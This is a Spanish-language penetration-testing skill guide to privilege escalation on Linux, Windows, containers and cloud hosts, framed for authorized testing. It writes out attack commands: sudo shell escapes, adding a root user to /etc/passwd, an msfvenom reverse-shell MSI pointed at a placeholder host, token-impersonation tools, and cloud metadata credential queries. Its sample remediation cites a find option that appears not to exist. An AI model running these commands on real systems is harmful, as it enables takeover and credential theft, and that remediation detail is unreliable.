---
name: evaluacion-de-escalada-de-privilegios
description: 'Realiza evaluaciones de escalada de privilegios en sistemas Linux y Windows comprometidos para identificar rutas desde acceso con bajos privilegios hasta control root o SYSTEM. El evaluador enumera configuraciones erróneas, servicios vulnerables, exploits de kernel, binarios SUID, rutas de servicio sin comillas y almacenes de credenciales para demostrar el impacto total de un compromiso inicial. Se activa para solicitudes que involucren pruebas de escalada de privilegios, explotación local, escalada post-compromiso o evaluación de seguridad a nivel de SO.

  '
domain: cybersecurity
subdomain: penetration-testing
tags:
- escalada-de-privilegios
- post-explotacion
- privesc-Linux
- privesc-Windows
- explotacion-local
d3fend_techniques:
- Executable Denylisting
- Execution Isolation
- File Metadata Consistency Validation
- Restore Access
- Password Authentication
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1068
---
# Evaluación de Escalada de Privilegios

## Cuándo Usar

- Después de obtener acceso inicial con bajos privilegios durante una prueba de penetración para demostrar el compromiso total del sistema
- Al evaluar el endurecimiento de seguridad de servidores Linux y Windows frente a ataques locales de escalada de privilegios
- Al evaluar si las herramientas de detección y respuesta en endpoints (EDR) detectan técnicas comunes de escalada de privilegios
- Al probar la eficacia de políticas de privilegio mínimo y listas blancas de aplicaciones en endpoints
- Al validar que los controles de escape de contenedores y máquinas virtuales estén configurados adecuadamente

**No usar** sin autorización por escrito, contra sistemas en producción donde la explotación pueda causar tiempo de inactividad, ni para desplegar exploits de kernel en sistemas sin aprobación previa y capacidad de reversión.

## Requisitos Previos

- Acceso shell con bajos privilegios (reverse shell, SSH, RDP) al sistema objetivo obtenido por medios autorizados
- Scripts de enumeración de escalada de privilegios: `linPEAS` (Linux), `winPEAS` (Windows), Linux Smart Enumeration (`LSE`)
- Exploits de kernel compilados para CVE comunes o acceso a herramientas de compilación en el objetivo
- Referencia GTFOBins para abuso de binarios SUID/sudo en Linux y referencia LOLBAS para binarios living-off-the-land en Windows
- Binarios precompilados de post-explotación para la arquitectura objetivo si no hay compilación disponible en el objetivo

## Flujo de Trabajo

### Paso 1: Enumeración del Sistema

Recopile información integral sobre el sistema objetivo:

**Enumeración en Linux:**
- `id && whoami` - Usuario actual y pertenencia a grupos
- `uname -a` - Versión del kernel para identificación de exploits de kernel
- `cat /etc/os-release` - Distribución y versión
- `sudo -l` - Comandos que el usuario actual puede ejecutar como root mediante sudo
- `find / -perm -4000 -type f 2>/dev/null` - Binarios SUID
- `find / -perm -2000 -type f 2>/dev/null` - Binarios SGID
- `crontab -l && ls -la /etc/cron*` - Tareas programadas ejecutándose como root
- `ps aux | grep root` - Procesos ejecutándose como root
- `cat /etc/passwd` - Cuentas de usuario (buscar usuarios adicionales con UID 0)
- `find / -writable -type d 2>/dev/null` - Directorios con permisos de escritura para cualquier usuario
- Ejecute `linpeas.sh` para enumeración automatizada integral

**Enumeración en Windows:**
- `whoami /priv` - Privilegios del usuario actual (buscar `SeImpersonatePrivilege`, `SeDebugPrivilege`)
- `systeminfo` - Versión de SO, nivel de parches, arquitectura
- `wmic service get name,pathname,startmode` - Rutas de servicio sin comillas
- `icacls "C:\Program Files" /T` - Directorios escribibles en Program Files
- `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` - Comprobación de AlwaysInstallElevated
- `cmdkey /list` - Credenciales almacenadas en Windows
- `schtasks /query /fo LIST /v` - Tareas programadas con sus cuentas de ejecución
- Ejecute `winPEAS.exe` para enumeración automatizada integral

### Paso 2: Vectores de Escalada de Privilegios en Linux

Pruebe sistemáticamente los vectores de escalada identificados:

- **Configuraciones erróneas de Sudo**: Si `sudo -l` muestra entradas como `(ALL) NOPASSWD: /usr/bin/vim`, use GTFOBins para escalar:
  - `sudo vim -c ':!/bin/bash'` para abrir una shell root
  - Entradas peligrosas comunes en sudo: `vim`, `less`, `find`, `nmap`, `python`, `perl`, `ruby`, `awk`, `env`
- **Abuso de binarios SUID**: Si se identifica un binario SUID que permite ejecución arbitraria de comandos, escape de shell o lectura de archivos:
  - SUID personalizado: verifique si llama a otros programas sin rutas absolutas (inyección de `PATH`)
  - SUID conocido: consulte GTFOBins para explotación de binarios SUID estándar
- **Explotación de trabajos cron**: Si un trabajo cron ejecuta un script escribible por el usuario actual, o ejecuta un script desde un directorio escribible:
  - Modifique el script para agregar una reverse shell o copia SUID de bash
  - Explotación cron basada en `PATH`: si el trabajo cron llama a un comando sin ruta absoluta y `PATH` es escribible
- **Exploits de kernel**: Compare la versión del kernel con exploits conocidos:
  - DirtyPipe (CVE-2022-0847): kernel Linux 5.8-5.16.11
  - DirtyCow (CVE-2016-5195): kernel Linux 2.6.22-4.8.3
  - PwnKit (CVE-2021-4034): vulnerabilidad en Polkit `pkexec` que afecta la mayoría de las distribuciones Linux
- **Abuso de capacidades**: `getcap -r / 2>/dev/null` para encontrar binarios con capacidades elevadas (`cap_setuid`, `cap_dac_override`)
- **`/etc/passwd` escribible**: Si `/etc/passwd` tiene permisos de escritura, agregue un nuevo usuario root: `echo 'newroot:$1$hash:0:0::/root:/bin/bash' >> /etc/passwd`

### Paso 3: Vectores de Escalada de Privilegios en Windows

Pruebe rutas de escalada específicas de Windows:

- **Suplantación de tokens**: Si el usuario posee `SeImpersonatePrivilege` (común en cuentas de servicio e IIS):
  - Use `JuicyPotato.exe`, `PrintSpoofer.exe` o `GodPotato.exe` para suplantar a SYSTEM
  - `PrintSpoofer.exe -i -c "cmd /c whoami"` -> `NT AUTHORITY\SYSTEM`
- **Rutas de servicio sin comillas**: Si un servicio tiene una ruta sin comillas con espacios (p. ej., `C:\Program Files\My App\service.exe`) y puede escribir en un directorio intermedio:
  - Coloque un ejecutable malicioso en `C:\Program Files\My.exe` que se ejecutará cuando se reinicie el servicio
- **Binarios de servicio escribibles**: Si puede modificar el ejecutable de un servicio que se ejecuta como SYSTEM:
  - Reemplace el binario con una reverse shell y reinicie el servicio
- **AlwaysInstallElevated**: Si tanto las claves de registro HKLM como HKCU de `AlwaysInstallElevated` están establecidas en 1:
  - Genere un MSI malicioso: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o shell.msi`
  - Instale con privilegios elevados: `msiexec /quiet /qn /i shell.msi`
- **Credenciales almacenadas**: Verifique credenciales en `cmdkey /list`, claves de registro AutoLogon, `unattend.xml`, archivos `web.config` e historial de PowerShell
- **Secuestro de DLL**: Identifique servicios que carguen DLL desde directorios escribibles. Use Process Monitor para encontrar cargas de DLL faltantes y luego coloque una DLL maliciosa.
- **Tareas programadas**: Encuentre tareas que se ejecuten como SYSTEM con scripts o binarios escribibles

### Paso 4: Escalada en Contenedores y Nube

Pruebe rutas de escalada en entornos contenerizados y en la nube:

- **Escape de Docker**: Verifique si el contenedor se ejecuta en modo privilegiado (`--privileged`), tiene montado el socket de Docker (`/var/run/docker.sock`) o tiene la capacidad `SYS_ADMIN`
- **Escalada de pod en Kubernetes**: Verifique tokens de cuenta de servicio con permisos `cluster-admin`, espacios de nombres `hostPID`/`hostNetwork` o montajes de volumen `hostPath`
- **Metadatos en la nube**: Acceda a metadatos de instancia en la nube desde hosts comprometidos (`http://169.254.169.254/latest/meta-data/`) para descubrir roles IAM, credenciales e información de instancia
- **Abuso de roles IAM**: Si se descubren credenciales en la nube, enumere los permisos IAM y pruebe escalada de privilegios mediante manipulación de políticas IAM

### Paso 5: Documentación y Evaluación de Impacto

Documente la ruta completa de escalada y el impacto en el negocio:

- Registre cada comando ejecutado durante la escalada con marcas de tiempo
- Capture prueba de acceso elevado (`whoami` mostrando root/SYSTEM, acceso a archivos restringidos)
- Documente qué datos o sistemas se vuelven accesibles con el nivel de privilegio elevado
- Mapee la técnica de escalada a MITRE ATT&CK (`T1548` - Abuse Elevation Control Mechanism, `T1068` - Exploitation for Privilege Escalation)
- Proporcione remediación específica para cada vector de escalada identificado

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Binario SUID** | Binario de Linux con el bit Set User ID habilitado, que se ejecuta con los privilegios del propietario del archivo (normalmente root) sin importar quién lo ejecute |
| **SeImpersonatePrivilege** | Privilegio de Windows que permite a un proceso suplantar el token de seguridad de otro usuario, comúnmente abusado por cuentas de servicio para escalar a SYSTEM |
| **Exploit de Kernel** | Exploit dirigido a una vulnerabilidad en el kernel del sistema operativo para obtener acceso ring-0 o root/SYSTEM |
| **GTFOBins** | Lista curada de binarios Unix que pueden ser explotados para escalada de privilegios, lectura/escritura de archivos o escape de shell cuando están mal configurados |
| **LOLBAS** | Living Off The Land Binaries and Scripts; binarios legítimos de Windows que pueden ser abusados para ejecución de código, operaciones de archivo o persistencia |
| **Secuestro de DLL** | Explotación del orden de búsqueda de DLL en Windows para cargar una DLL maliciosa colocándola en un directorio buscado antes de la ubicación legítima |
| **Suplantación de Token** | Técnica de Windows donde un proceso comprometido con privilegios apropiados captura y usa el token de acceso de otro usuario para ejecutar comandos como dicho usuario |

## Herramientas y Sistemas

- **linPEAS / winPEAS**: Scripts automatizados de enumeración de escalada de privilegios que verifican cientos de vectores potenciales en Linux y Windows
- **GTFOBins / LOLBAS**: Bases de datos de referencia de binarios Unix y Windows explotables para escalada de privilegios cuando están mal configurados
- **PrintSpoofer / GodPotato**: Herramientas de escalada de privilegios en Windows que explotan `SeImpersonatePrivilege` para lograr acceso SYSTEM desde cuentas de servicio
- **Linux Exploit Suggester**: Script que compara la versión del kernel objetivo frente a una base de datos de exploits conocidos para identificar exploits aplicables

## Escenarios Comunes

### Escenario: Escalada de Privilegios en un Servidor Web Linux

**Contexto**: Durante una prueba de penetración, el evaluador obtuvo una shell de bajos privilegios como `www-data` en un servidor web Ubuntu 22.04 mediante una vulnerabilidad de carga de archivos PHP. El objetivo es escalar a root para demostrar el compromiso total del servidor.

**Enfoque**:
1. Ejecute `linpeas.sh`, el cual identifica que `www-data` puede ejecutar `/usr/bin/find` como root mediante sudo sin contraseña
2. Verifique con `sudo -l`: `(root) NOPASSWD: /usr/bin/find`
3. Consulte GTFOBins para la entrada sudo de `find`: `sudo find . -exec /bin/bash -p \; -quit`
4. Ejecute el comando y obtenga una shell root
5. Como root, acceda a `/etc/shadow` para extraer hashes de contraseña, lea credenciales de base de datos de la configuración de la aplicación y acceda a la base de datos MySQL que contiene PII de clientes
6. Documente: acceso inicial como `www-data` -> configuración errónea de sudo -> shell root -> acceso a base de datos -> 75,000 registros de clientes accesibles

**Errores Comunes**:
- Ejecutar exploits de kernel sin probar primero en un sistema similar, arriesgando un *kernel panic* y caída del sistema
- No verificar entornos de contenedores donde el aparente acceso root puede estar limitado al espacio de nombres del contenedor
- Ignorar endpoints de metadatos en la nube accesibles desde el host comprometido que pueden proporcionar credenciales IAM
- No enumerar capacidades y binarios SUID después de comprobar sudo, pasando por alto rutas alternativas de escalada

## Formato de Salida

```
## Finding: Sudo Misconfiguration Allowing Root Escalation via find

**ID**: PRIV-001
**Severity**: Critical (CVSS 8.8)
**Affected Host**: web-prod-01 (10.10.5.15)
**OS**: Ubuntu 22.04 LTS
**Initial Access**: www-data (via PHP file upload - WEB-004)
**Escalation Technique**: MITRE ATT&CK T1548.003 - Sudo and Sudo Caching

**Description**:
The www-data user is configured in /etc/sudoers to execute /usr/bin/find as root
without a password. The find command supports the -exec flag which can spawn a
root shell, effectively granting www-data unrestricted root access.

**Proof of Concept**:
www-data@web-prod-01:~$ sudo -l
(root) NOPASSWD: /usr/bin/find
www-data@web-prod-01:~$ sudo find . -exec /bin/bash -p \; -quit
root@web-prod-01:~# id
uid=0(root) gid=0(root) groups=0(root)

**Impact**:
Full root access on the production web server. From root, the tester accessed
database credentials in /var/www/app/.env, connected to MySQL, and confirmed
read access to 75,000 customer records including names, emails, and addresses.

**Remediation**:
1. Remove the /usr/bin/find sudo entry for www-data
2. If find access is required, restrict it to specific directories with --no-exec
3. Audit all sudo entries for binaries listed in GTFOBins
4. Implement sudo logging with auditd for all privileged command execution
```
